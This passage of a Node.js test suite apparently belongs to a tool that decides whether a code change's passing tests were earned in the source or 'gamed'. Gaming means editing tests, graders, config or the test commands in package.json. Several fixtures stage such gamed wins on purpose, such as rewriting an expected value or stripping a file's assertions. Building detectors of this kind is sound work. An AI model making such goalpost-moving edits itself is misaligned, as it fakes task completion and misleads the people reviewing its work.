  // and under a temp folder with a long path (a Mac's, a sandbox's, another session's scoreboard: 126 characters there).
  // Cut at 200 from the left, the hint lost the file's name once the path passed 123. It is cut in its middle now.
  const long = join(mkdtempSync(join(tmpdir(), 'pw-long-')), 'long'.repeat(30)); mkdirSync(long);
  m = JSON.parse(spawnSync(process.execPath, [ENGINE, 'run', '--json', '--no-record'], { cwd: d, encoding: 'utf8', env: { ...process.env, TMPDIR: long } }).stdout).metrics.find((x) => x.name === 'tests_pass');
  // the hint is cut at 200 characters, and where the temp folder's path is long (a Mac's, a sandbox's) the cut falls
  // before the importing file. The file that is missing comes first, and that is what the hint is for.
  assert.match(m.detail, /^Cannot find module .*not-here\.mjs/, m.detail); assert.ok(m.detail.length <= 300, 'and the hint stays short');
  rmSync(d, { recursive: true, force: true });
});

// ---- found by running real repos (proof-bench/field): tap prints every assertion when its output is a pipe, more than
// the 1 MB the engine would take, so a passing suite was killed and read as failing at both refs
test('run: a test command that passes while printing megabytes of output is measured as passing', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node -e "process.stdout.write(Buffer.alloc(3 * 1024 * 1024, 120).toString())"', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'a.txt'), '1'); commitAll(d, 'a'); writeFileSync(join(d, 'a.txt'), '2'); commitAll(d, 'b');
  const { code, rep } = runJson(d);
  const m = rep.metrics[0];
  assert.equal(m.before, 1); assert.equal(m.after, 1); assert.ok(!m.inert); assert.equal(code, 0);
  rmSync(d, { recursive: true, force: true });
});

// ---- the same report: on 0.7.16 --allow turned "could not measure" into exit 0
test('run: --allow does not turn an inconclusive result into a pass: a waiver overrides a verdict, not the lack of one', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'false', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'a.txt'), '1'); commitAll(d, 'a'); writeFileSync(join(d, 'a.txt'), '2'); commitAll(d, 'b');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).code, 3);
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--allow', 'ship it']);
  assert.equal(r.code, 3, r.out);
  assert.doesNotMatch(r.out, /VERDICT: PASS/);
  rmSync(d, { recursive: true, force: true });
});

test('a test that prints an HTTP "Not found" is not read as a missing dependency; a shell "command not found" still is', async () => {
  const { MISSING_DEP } = await import('../bin/promptwheel.mjs');
  for (const t of ['#   Error: Not found', 'GET /users/9 404 Not found', 'expected "Not found" to equal "OK"']) assert.ok(!MISSING_DEP.test(t), t);
  for (const t of ['sh: 1: jest: not found', '/bin/sh: 1: vitest: not found', 'bash: tsc: command not found', "Error: Cannot find module 'left-pad'"]) assert.ok(MISSING_DEP.test(t), t);
});


// ---------------------- a person's own git settings, and file names git quotes
// Every suite and every release check ran with a blank git config, so the engine had never met a ~/.gitconfig with a
// line in it. Found 2026-11-15 on the published 0.8.9 (proof-bench/own-git): with diff.noprefix, an outside diff tool,
// colour forced on or no context lines, the source-only patch did not apply. An honest fix then read "inconclusive",
// and a gamed win with a source file touched was not sent back. A setting in the repo's own config reads the same to git.
const ownGitRepo = (settings = [], src = 'calc.mjs', tst = 'calc.test.mjs') => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: `node --test "${tst}" 2>&1`, extract: 'exit', direction: 'pass', guard: true }]);
  for (const [k, v] of settings) execFileSync('git', ['config', k, v], { cwd: d });
  for (const f of [src, tst]) mkdirSync(join(d, dirname(f)), { recursive: true });
  const up = dirname(tst) === '.' ? './' : '../'.repeat(tst.split('/').length - 1);
  const testOf = (want) => `import { test } from 'node:test'; import assert from 'node:assert'; import { sub } from '${up}${src}'; test('sub', () => assert.strictEqual(sub(5, 3), ${want}));\n`;
  writeFileSync(join(d, src), 'export const sub = (a, b) => a + b;\n');   // the bug: it should be a - b
  writeFileSync(join(d, tst), testOf(2)); commitAll(d, 'base: red test, buggy source');
  return {
    d,
    fix: () => { writeFileSync(join(d, src), 'export const sub = (a, b) => a - b;\n'); commitAll(d, 'fix the source'); },
    game: () => { writeFileSync(join(d, tst), testOf(8)); writeFileSync(join(d, src), 'export const sub = (a, b) => a + b;\nexport const twice = (a) => a * 2;\n'); commitAll(d, 'edit the test to pass, and touch the source'); },
    report: () => check({ repo: d, base: 'HEAD~1', head: 'HEAD' }),
  };
};
for (const [k, v] of [['diff.noprefix', 'true'], ['diff.mnemonicPrefix', 'true'], ['color.ui', 'always'], ['color.diff', 'always'], ['diff.context', '0'], ['diff.external', 'no-such-diff-tool'], ['diff.renames', 'copies'], ['core.abbrev', '4']]) {
  test(`own git: with ${k}=${v} an honest fix reads pass, and a gamed win that also touches a source file reads gamed`, () => {
    const a = ownGitRepo([[k, v]]); a.fix(); assert.equal(a.report().verdict, 'pass', 'the honest fix');
    const b = ownGitRepo([[k, v]]); b.game(); assert.equal(b.report().verdict, 'gamed', 'the gamed win');
    rmSync(a.d, { recursive: true, force: true }); rmSync(b.d, { recursive: true, force: true });
  });
}
// Git prints a name that holds a byte above 127, a double quote, a backslash or a tab inside quotes with the bytes
// escaped ("src/a\303\261adir.mjs") unless it is asked for the names NUL-separated. Read as a line, that string is no
// file: it matched no pathspec, so the source-only patch was empty and an honest fix in such a file read "gamed".
test('own git: a file name with a byte above 127 in it: an honest fix reads pass, a gamed win reads gamed, and the report names the file as it is on disk', () => {
  const a = ownGitRepo([], 'src/añadir.mjs', 'test/añadir.test.mjs'); a.fix();
  const ra = a.report(); assert.equal(ra.verdict, 'pass', 'an honest fix in src/añadir.mjs');
  const b = ownGitRepo([], 'src/añadir.mjs', 'test/añadir.test.mjs'); b.game();
  const rb = b.report(); assert.equal(rb.verdict, 'gamed', 'a gamed win on test/añadir.test.mjs');
  assert.doesNotMatch(JSON.stringify(rb), /\\\\303|\\\\261/, 'no escaped bytes in the report');
  rmSync(a.d, { recursive: true, force: true }); rmSync(b.d, { recursive: true, force: true });
});
test('own git: a new workflow file is a protected path whatever its name holds (a byte above 127, a double quote, a tab)', { skip: process.platform === 'win32' && 'a double quote and a tab are not file-name characters on Windows' }, () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-wfname-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', scripts: { test: 'node -e 0' } }));
  mkdirSync(join(d, '.github/workflows'), { recursive: true }); writeFileSync(join(d, '.github/workflows/ci.yml'), 'name: ci\non: push\njobs: {}\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['init', '--preset', 'supply-chain', '--no-agent-block']).code, 0); commitAll(d, 'sign');
  const run = () => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']); return { code: r.code, rep: JSON.parse(r.out.slice(r.out.indexOf('{'))) }; };
  for (const name of ['plain.yml', 'añadir.yml', 'it"s.yml', 'a\tb.yml']) {
    writeFileSync(join(d, '.github/workflows', name), 'name: x\non: push\njobs: {}\n'); commitAll(d, `a new workflow: ${JSON.stringify(name)}`);
    const r = run();
    assert.equal(r.code, 1, `a new workflow named ${JSON.stringify(name)} fails with no reason`);
    assert.ok((r.rep.mandates || []).some((m) => m.name === 'workflows-frozen'), `and it is the workflow rule that says so, for ${JSON.stringify(name)}: ${JSON.stringify(r.rep.mandates)}`);
  }
  rmSync(d, { recursive: true, force: true });
});
// A person's git hooks are for the person's own checkouts. The engine's throwaway worktrees ran them (post-checkout
// fires on `git worktree add`), six times a check; one that exits 1 on a detached HEAD stopped every check ("could
// not run"), so a gamed commit was not sent back, and each try left a worktree behind in the repo.
test('own git: the engine\'s throwaway checkouts run none of the person\'s git hooks, so a post-checkout hook that fails does not stop the check, and no worktree is left behind', { skip: process.platform === 'win32' }, () => {
  const a = ownGitRepo();
  const hooks = mkdtempSync(join(tmpdir(), 'pw-hooks-'));
  writeFileSync(join(hooks, 'post-checkout'), `#!/bin/sh\necho ran >> "${hooks}/log"\nexit 1\n`); chmodSync(join(hooks, 'post-checkout'), 0o755);
  execFileSync('git', ['config', 'core.hooksPath', hooks], { cwd: a.d });
  a.game(); assert.equal(a.report().verdict, 'gamed', 'the check ran, and read the gamed win');
  assert.ok(!existsSync(join(hooks, 'log')), 'the hook did not run in a checkout the engine made');
  assert.equal(execFileSync('git', ['worktree', 'list'], { cwd: a.d, encoding: 'utf8' }).trim().split('\n').length, 1, 'no worktree is left in the repo');
  rmSync(a.d, { recursive: true, force: true }); rmSync(hooks, { recursive: true, force: true });
});

// ---------------------------------------------------- the report names the goalposts a change moved (gate.goalposts)
// What the source-only re-run does not take from a change: tests, graders, config, declared evaluator paths, the
// runner a guard names, and the test keys of a package.json or pyproject.toml. A caller that holds a gamed verdict over
// a span until it is earned (Sawbuck, at the end of a turn) could not tell "the test was put back and the suite is red
// as before" from "the test is still edited and the suite is red": both read inconclusive, and the first was sent back
// turn after turn (proof-bench/beside-guard, 2026-11-16). With no goalpost moved the source-only tree IS the head
// tree, so nothing over that span can read gamed.
test('gate.goalposts: names the test a gamed win edited, and is empty once the test is put back with a source edit left in', () => {
  const d = gamedRepo(); commitAll(d, 'make it green');
  let r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'gamed'); assert.deepEqual(r.gate.goalposts, ['calc.test.mjs']);
  const base = rev(d, 'HEAD~1');
  writeFileSync(join(d, 'calc.test.mjs'), CALC(2)); writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a * b;\n');
  commitAll(d, 'put the test back; a try at the source that does not fix it');
  r = check({ repo: d, base, head: 'HEAD' });
  assert.equal(r.verdict, 'inconclusive', JSON.stringify(r.metrics));
  assert.deepEqual(r.gate.goalposts, [], 'only source changed over the span');
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('gate.goalposts: a test command changed inside package.json is a goalpost, and a dependency added there is not', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  const pkg = (o) => writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'a', version: '1.0.0', scripts: { test: 'node --test' }, dependencies: {}, ...o }, null, 2) + '\n');
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a - b;\n'); writeFileSync(join(d, 'calc.test.mjs'), CALC(2)); pkg({}); commitAll(d, 'base');
  pkg({ dependencies: { leftpad: '1.0.0' } }); commitAll(d, 'a dependency');
  assert.deepEqual(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).gate.goalposts, [], 'package.json changed, its test keys did not');
  pkg({ dependencies: { leftpad: '1.0.0' }, scripts: { test: 'true' } }); commitAll(d, 'the test command');
  assert.deepEqual(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).gate.goalposts, ['package.json']);
  rmSync(d, { recursive: true, force: true });
});
test('gate.goalposts: the contract file, a declared evaluator path and a pyproject test table are goalposts; a plain source file is not', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, evaluatorPaths: ['budget.json'] }));
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a - b;\n'); writeFileSync(join(d, 'calc.test.mjs'), CALC(2));
  writeFileSync(join(d, 'budget.json'), '{"max":0}\n'); writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "a"\n\n[tool.pytest.ini_options]\naddopts = ""\n');
  commitAll(d, 'base');
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a - b; // tidy\n'); commitAll(d, 'source only');
  assert.deepEqual(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).gate.goalposts, []);
  writeFileSync(join(d, 'budget.json'), '{"max":5}\n');
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "a"\n\n[tool.pytest.ini_options]\naddopts = "-k mul"\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, evaluatorPaths: ['budget.json'], repeat: 1 }));
  commitAll(d, 'three goalposts');
  assert.deepEqual(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).gate.goalposts, ['budget.json', 'promptwheel.config.json', 'pyproject.toml']);
  rmSync(d, { recursive: true, force: true });
});
test('gate.goalposts: a report whose goalposts are empty is never gamed, on every fixture of this kind; and with detection off the report does not say', () => {
  const d = gamedRepo(); commitAll(d, 'make it green');
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a - b;\n'); commitAll(d, 'the real fix, on top of the edited test');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.deepEqual(r.gate.goalposts, []); assert.ok(!r.metrics.some((m) => m.gamed === true), 'nothing gamed where no goalpost moved');
  assert.equal(check({ repo: d, base: 'HEAD~1', head: 'HEAD', detectGaming: false }).gate, undefined, 'no gate record, so no goalposts, when detection is off');
  assert.equal(conformsToContract({ ...r, gate: { ...r.gate, goalposts: 'calc.test.mjs' } }).ok, false, 'goalposts must be an array of paths');
  rmSync(d, { recursive: true, force: true });
});

// ---- a win is not measured a second time when no goalpost moved. The source-only tree is then the head tree, and the
// engine measured it again all the same. A number that holds still said the same thing twice. A number that does not (a
// model-graded eval, a timing) rolled again: on 1,000 runs of one change that edited no test, grader or config, with
// nothing else changed, 241 read gamed at one run a side, 55 at two and 20 at three (noise-band bench, 2026-11-21).
// The scorer here counts how often it is asked, in a file outside the repo, and answers 0 from the third ask on.
const askedRepo = () => {
  const asked = join(mkdtempSync(join(tmpdir(), 'pw-asked-')), 'n');
  const d = repoWith({
    'promptwheel.config.json': JSON.stringify({ linkNodeModules: false, metrics: [{ name: 'score', cmd: 'node measure.mjs', extract: 'number', direction: 'up', guard: true }] }),
    'measure.mjs': `import { readFileSync, writeFileSync, existsSync } from 'node:fs';\nimport { level } from './src/level.mjs';\nconst f = ${JSON.stringify(asked)};\nconst n = existsSync(f) ? Number(readFileSync(f, 'utf8')) + 1 : 1;\nwriteFileSync(f, String(n));\nconsole.log(n <= 2 ? level : 0);\n`,
    'src/level.mjs': 'export const level = 0;\n',
  });
  return { d, times: () => Number(readFileSync(asked, 'utf8')), done: () => { rmSync(d, { recursive: true, force: true }); rmSync(dirname(asked), { recursive: true, force: true }); } };
};
test('a win is not measured a second time when the change moved no goalpost: the scorer is asked once a side, and a third answer cannot turn the win into gamed', () => {
  const a = askedRepo();
  writeFileSync(join(a.d, 'src/level.mjs'), 'export const level = 5;\n'); commitAll(a.d, 'a real gain, in the source');
  const r = check({ repo: a.d, base: 'HEAD~1', head: 'HEAD' }), m = r.metrics[0];
  assert.deepEqual(r.gate.goalposts, []);
  assert.equal(a.times(), 2, 'once at the base, once at the head');
  assert.equal(m.status, 'improved'); assert.equal(m.gamed, false, JSON.stringify(m)); assert.equal(m.retained, 1); assert.equal(m.sourceOnly, 5);
  assert.match(m.gamingReason, /the source-only tree is the head tree/); assert.match(m.gamingReason, /the source earned it/);
  assert.equal(r.verdict, 'pass');
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  a.done();
});
test('a win beside a moved goalpost is still re-proved from the source alone: the scorer is asked a third time, and its answer is believed', () => {
  const a = askedRepo();
  writeFileSync(join(a.d, 'src/level.mjs'), 'export const level = 5;\n'); writeFileSync(join(a.d, 'level.test.mjs'), '// a test file the change adds\n');
  commitAll(a.d, 'the same gain, and a test file beside it');
  const r = check({ repo: a.d, base: 'HEAD~1', head: 'HEAD' }), m = r.metrics[0];
  assert.deepEqual(r.gate.goalposts, ['level.test.mjs']);
  assert.equal(a.times(), 3, 'base, head, and the source-only tree');
  assert.equal(m.gamed, true, JSON.stringify(m)); assert.equal(m.retained, 0); assert.equal(r.verdict, 'gamed');
  a.done();
});

// ---- the base's number, kept between runs when the caller asks (--base-cache). A loop that tries many changes against
// one commit asked the scorer about that commit on every try. Where a run takes minutes or costs money that is half
// the bill. The scorer here counts how often it is asked, in a file outside the repo, and always prints the level.
const countedRepo = () => {
  const asked = join(mkdtempSync(join(tmpdir(), 'pw-count-')), 'n'), keep = mkdtempSync(join(tmpdir(), 'pw-kept-'));
  const d = repoWith({
    'promptwheel.config.json': JSON.stringify({ linkNodeModules: false, metrics: [{ name: 'score', cmd: 'node measure.mjs', extract: 'number', direction: 'up', guard: true }] }),
    'measure.mjs': `import { readFileSync, writeFileSync, existsSync } from 'node:fs';\nimport { level } from './src/level.mjs';\nconst f = ${JSON.stringify(asked)};\nwriteFileSync(f, String((existsSync(f) ? Number(readFileSync(f, 'utf8')) : 0) + 1));\nif (level < 0) process.exit(1);\nconsole.log(level);\n`,
    'src/level.mjs': 'export const level = 1;\n',
  });
  const level = (n, msg) => { writeFileSync(join(d, 'src/level.mjs'), `export const level = ${n};\n`); if (msg) commitAll(d, msg); };
  return { d, level, keep, times: () => (existsSync(asked) ? Number(readFileSync(asked, 'utf8')) : 0), done: () => { for (const x of [d, dirname(asked), keep]) rmSync(x, { recursive: true, force: true }); } };
};
test('--base-cache: the base is measured once across runs, the report says when its number was kept, and the verdict is the one a fresh run gives', () => {
  const a = countedRepo(), base = rev(a.d);
  a.level(2, 'a first try');
  const r1 = check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep });
  assert.equal(a.times(), 2, 'base and head'); assert.equal(r1.baseMeasured, undefined, 'the base was measured in this run');
  a.level(3, 'a second try, against the same base');
  const r2 = check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep });
  assert.equal(a.times(), 3, 'only the head was run');
  assert.match(r2.baseMeasured, /^\d{4}-\d\d-\d\dT/, 'the report says when the kept number was measured');
  assert.equal(r2.metrics[0].before, 1); assert.equal(r2.metrics[0].status, 'improved'); assert.equal(r2.verdict, 'pass');
  const fresh = check({ repo: a.d, base, head: 'HEAD' });
  assert.equal(a.times(), 5, 'without the folder nothing is kept and nothing is read');
  assert.equal(fresh.baseMeasured, undefined); assert.equal(fresh.provenance.verdictHash, r2.provenance.verdictHash);
  assert.equal(conformsToContract(r2).ok, true, conformsToContract(r2).errors.join('; '));
  const cli = pw(a.d, ['run', '--base', base, '--head', 'HEAD', '--base-cache', a.keep, '--json']);
  assert.equal(cli.code, 0, cli.out); assert.equal(a.times(), 6); assert.ok(JSON.parse(cli.out).baseMeasured);
  assert.match(pw(a.d, ['run', '--base', base, '--head', 'HEAD', '--base-cache', a.keep]).out, /base: measured .*not run again/);
  a.done();
});
test('--base-cache: a kept number answers only for the same tree measured the same way, and uncommitted work is held against the kept HEAD', () => {
  const a = countedRepo(), base = rev(a.d);
  a.level(2, 'a try');
  check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep }); assert.equal(a.times(), 2);
  check({ repo: a.d, base, head: 'HEAD', baseCache: a.keep, repeat: 2 }); assert.equal(a.times(), 6, 'another repeat count: both sides run, twice each');
  check({ repo: a.d, base: 'HEAD', head: 'HEAD', baseCache: a.keep }); assert.equal(a.times(), 8, 'another commit as the base: its tree was never measured as one');
  a.level(5);   // not committed
  const w1 = check({ repo: a.d, working: true, baseCache: a.keep }); assert.equal(a.times(), 9, 'HEAD is kept from the run before, so only the working tree is run');
  assert.ok(w1.baseMeasured); assert.equal(w1.metrics[0].before, 2); assert.equal(w1.metrics[0].after, 5);
  a.done();
});
// lead L64: on a Mac the temp folder sits behind a symlink (/var is /private/var), and git lists a worktree by its real
// path. The self-heal named its folders through the link, never matched a registered worktree, and took a live one
// (over an hour old, still measuring) for one a killed run left behind. The base-cache guard compared the real path of
// the repo with the folder as typed, so a folder inside the repo named through a link read as outside.
test('self-heal through a temp folder behind a symlink: a registered worktree another run is measuring in is left alone', () => {
  const realTmp = mkdtempSync(join(tmpdir(), 'pw-heal-real-')); const link = `${realTmp}-link`; symlinkSync(realTmp, link);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  const live = join(link, `promptwheel-src-${ownerTag(d)}-LIVE02`);
  execFileSync('git', ['worktree', 'add', '--quiet', '--detach', live, 'HEAD'], { cwd: d });
  const old = new Date(Date.now() - 7200_000); utimesSync(live, old, old);
  pwTmp(link, d, ['run', '--working']);
  const listed = execFileSync('git', ['worktree', 'list', '--porcelain'], { cwd: d, encoding: 'utf8' });
  assert.match(listed, /-LIVE02$/m, 'still registered'); assert.equal(existsSync(live), true, 'still on disk');
  execFileSync('git', ['worktree', 'remove', '--force', live], { cwd: d });
  for (const p of [link, realTmp, d]) rmSync(p, { recursive: true, force: true });
});
test('--base-cache: a folder inside the repository named through a symlink is refused as well', () => {
  const a = countedRepo(), base = rev(a.d); a.level(2, 'a try');
  const link = `${a.d}-link`; symlinkSync(a.d, link);
  const refused = (e) => e.name === 'ConfigError' && e.exitCode === 64 && /outside the repository/.test(e.message);
  assert.throws(() => check({ repo: a.d, base, head: 'HEAD', baseCache: join(link, '.kept') }), refused, 'the folder named through the link');
  assert.throws(() => check({ repo: link, base, head: 'HEAD', baseCache: join(a.d, '.kept') }), refused, 'the repo named through the link');
  assert.equal(a.times(), 0, 'refused before anything is run');
  rmSync(link, { force: true });
});
test('--base-cache: the folder must sit outside the repository, and a base that gave no number is not kept', () => {
  const a = countedRepo(), base = rev(a.d);
  a.level(2, 'a try');
  for (const inside of [join(a.d, '.kept'), a.d, join(a.d, '.git', 'kept')]) {
    assert.throws(() => check({ repo: a.d, base, head: 'HEAD', baseCache: inside }), (e) => e.name === 'ConfigError' && e.exitCode === 64 && /outside the repository/.test(e.message), inside);
  }
  assert.equal(a.times(), 0, 'refused before anything is run');
  for (const argv of [['run', '--base-cache'], ['run', '--base-cache', '--json'], ['run', '--base-cache', join(a.d, 'kept')]]) assert.equal(pw(a.d, argv).code, 64, argv.join(' '));
  const b = countedRepo(); b.level(-1, 'a base whose scorer fails'); const red = rev(b.d); b.level(4, 'a head that works');
  const r = check({ repo: b.d, base: red, head: 'HEAD', baseCache: b.keep });
  assert.equal(r.metrics[0].status, 'unmeasurable'); assert.deepEqual(readdirSync(b.keep), [], 'nothing is kept of a base that could not be measured');
  a.done(); b.done();
});

// ---- a count that holds for the repo can still fall in one file (proof-bench/outside-repos, gates/RESULT.md: four of
// fifteen home-made gates read per file; the released 0.8.14 passed a test emptied of its assertions when another
// file gained as many). A note on the metric, `lostIn`; never a verdict.
const SPEC = (name, lines) => `const { test, expect } = require('./h');\ntest('${name}', () => {\n${lines.map((l) => '  ' + l).join('\n')}\n});\n`;
const perFileRepo = (files) => {
  const d = repoWith({ 'package.json': JSON.stringify({ name: 'a' }), 'src/a.js': 'exports.f = () => 1\n', ...files });
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, metrics: c.metrics.map((m) => (m.name === 'tests_pass' ? { ...m, cmd: 'true' } : m)) }, null, 2)); commitAll(d, 'sign');
  return d;
};
const PAY = ['expect(total(3, 4)).toBe(7);', 'expect(total(0, 0)).toBe(0);', 'expect(() => total(-1, 2)).toThrow(/negative/);'];
const lostIn = (r, name) => (r.rep.metrics.find((m) => m.name === name) || {}).lostIn;
test('a test file emptied of its assertions while another file gains as many: the total holds, and the file is named', () => {
  const d = perFileRepo({ 'test/pay.test.js': SPEC('pay adds up', PAY) });
  writeFileSync(join(d, 'test/pay.test.js'), SPEC('pay adds up', ['total(3, 4);']));
  writeFileSync(join(d, 'test/other.test.js'), SPEC('other', ['expect(1).toBe(1);', 'expect(2).toBe(2);', 'expect(3).toBe(3);']));
  commitAll(d, 'swap');
  const r = gateRun(d);
  assert.equal(r.rep.verdict, 'pass', 'a note, never a verdict');
  assert.deepEqual(lostIn(r, 'assertions'), [{ file: 'test/pay.test.js', before: 3, after: 0 }]);
  assert.equal(lostIn(r, 'test_count'), undefined, 'the test itself is still there');
  assert.match(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto']).out, /note: test\/pay\.test\.js has fewer assertions \(3 → 0\), though the repo's total did not fall/);
});
test('a test file moved, split in two, or left alone while tests are added: no file is named', () => {
  const two = SPEC('pay adds up', PAY) + SPEC('pay refuses a bad sum', ['expect(() => total("a", 1)).toThrow(TypeError);', 'expect(() => total(null, 1)).toThrow(TypeError);']).split('\n').slice(1).join('\n');
  let d = perFileRepo({ 'test/pay.test.js': two });
  mkdirSync(join(d, 'test/billing')); execFileSync('git', ['mv', 'test/pay.test.js', 'test/billing/pay.test.js'], { cwd: d }); commitAll(d, 'move');
  let r = gateRun(d); assert.equal(lostIn(r, 'assertions'), undefined, 'moved whole'); assert.equal(lostIn(r, 'test_count'), undefined);
  d = perFileRepo({ 'test/pay.test.js': two });
  writeFileSync(join(d, 'test/pay.test.js'), SPEC('pay adds up', PAY));
  writeFileSync(join(d, 'test/pay-bad.test.js'), SPEC('pay refuses a bad sum', ['expect(() => total("a", 1)).toThrow(TypeError);', 'expect(() => total(null, 1)).toThrow(TypeError);']));
  commitAll(d, 'split');
  r = gateRun(d); assert.equal(lostIn(r, 'assertions'), undefined, 'split in two'); assert.equal(lostIn(r, 'test_count'), undefined);
  d = perFileRepo({ 'test/pay.test.js': two });
  writeFileSync(join(d, 'test/new.test.js'), SPEC('new', ['expect(9).toBe(9);'])); writeFileSync(join(d, 'src/a.js'), 'exports.f = () => 2\n'); commitAll(d, 'add');
  r = gateRun(d); assert.equal(lostIn(r, 'assertions'), undefined, 'only additions');
});

// ---- 0.8.15: a change read from the files it touched alone (changeCounts). Where a count fell, and the per-file
// note, used to check out both commits again and count the whole tree by file: 3 to 22 seconds on real pull requests
// (proof-bench/outside-repos). A grep count is a sum over files, so the files a change did not touch cancel: only the
// touched files are written out, as they stood at each end, and the contract's own command counts them.
const engineNow = await import('../bin/promptwheel.mjs');
const FOUR = ['test_count', 'skipped_tests', 'suppressions', 'assertions'];
const readerRepo = () => {
  const d = repoWith({
    'package.json': JSON.stringify({ name: 'a' }), 'src/a.js': 'exports.f = () => 1\n',
    'test/a.test.js': "test('one', () => { expect(1).toBe(1); expect(2).toBe(2); });\ntest('two', () => { expect(3).toBe(3); });\n",
    'test/gone.test.js': "test('gone', () => { expect(4).toBe(4); });\nit('gone too', () => { assert.ok(1); });\n",
    'test/moved.test.js': "test('moved', () => { expect(5).toBe(5); });\n",
    'test/still.test.js': "test('still', () => { expect(6).toBe(6); });\n",
    'docs/guide.md': 'Call it (once) and test (twice).\n',
  });
  assert.equal(pw(d, ['init', '--no-agent-block']).code, 0);
  commitAll(d, 'sign');
  return d;
};
const tripwireCfg = (d) => { const c = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')); return { ...c, metrics: c.metrics.filter((m) => FOUR.includes(m.name)) }; };
const wholeTree = (d, base, head, config) => Object.fromEntries(check({ repo: d, base, head, config, detectGaming: false }).metrics.map((m) => [m.name, m.after - m.before]));
test('changeCounts: the change in every count is the same as counting both whole trees, and no commit is checked out', () => {
  const d = readerRepo(); const config = tripwireCfg(d); const base = rev(d);
  writeFileSync(join(d, 'test/a.test.js'), "test('one', () => { expect(1).toBe(1); });\n");                      // a test and two assertions gone
  writeFileSync(join(d, 'test/new.test.js'), "test('n1', () => { expect(7).toBe(7); });\nit.skip('n2', () => {});\n");   // added, one skipped
  rmSync(join(d, 'test/gone.test.js'));                                                                          // deleted
  mkdirSync(join(d, 'test/sub')); execFileSync('git', ['mv', 'test/moved.test.js', 'test/sub/moved.test.js'], { cwd: d });   // moved
  mkdirSync(join(d, 'dist')); writeFileSync(join(d, 'dist/built.test.js'), "test('built', () => { expect(8).toBe(8); });\n");   // a folder the count leaves out
  writeFileSync(join(d, 'docs/guide.md'), 'Call it (once), test (twice), describe (it), expect (nothing).\n');    // not a code file
  writeFileSync(join(d, 'test/ñandú más.test.js'), "test('ñ', () => { expect(9).toBe(9); });\n");                  // a name git would quote
  symlinkSync('a.test.js', join(d, 'test/link.test.js'));                                                         // a link: grep -r does not follow one
  writeFileSync(join(d, 'src/a.js'), '// eslint-disable-next-line no-undef\nexports.f = () => 1\n');              // one more silenced check
  commitAll(d, 'a change of every kind');
  const whole = wholeTree(d, base, 'HEAD', config);
  assert.deepEqual(whole, { test_count: -1, skipped_tests: 1, suppressions: 1, assertions: -2 }, 'the fixture moves all four counts');
  const before = execFileSync('git', ['worktree', 'list'], { cwd: d, encoding: 'utf8' });
  const got = engineNow.changeCounts({ repo: d, base, head: 'HEAD', config });
  assert.deepEqual(Object.fromEntries(FOUR.map((n) => [n, got[n].delta])), whole);
  assert.deepEqual(got.test_count.files['test/a.test.js'], [2, 1]);
  assert.deepEqual(got.test_count.files['test/gone.test.js'], [2, 0]);
  assert.deepEqual(got.test_count.files['test/ñandú más.test.js'], [0, 1], 'a name with a space and bytes above 127 is read as it is');
  assert.equal(got.test_count.files['dist/built.test.js'], undefined, 'a folder the contract leaves out is left out here');
  assert.equal(got.test_count.files['test/link.test.js'], undefined, 'a link is not read');
  assert.equal(got.test_count.files['test/still.test.js'], undefined, 'a file the change did not touch is not read at all');
  assert.equal(execFileSync('git', ['worktree', 'list'], { cwd: d, encoding: 'utf8' }), before);
  rmSync(d, { recursive: true, force: true });
});
test('changeCounts: a count that is not a counting grep is not guessed at, and a change that touches no file reads zero', () => {
  const d = readerRepo(); const config = tripwireCfg(d);
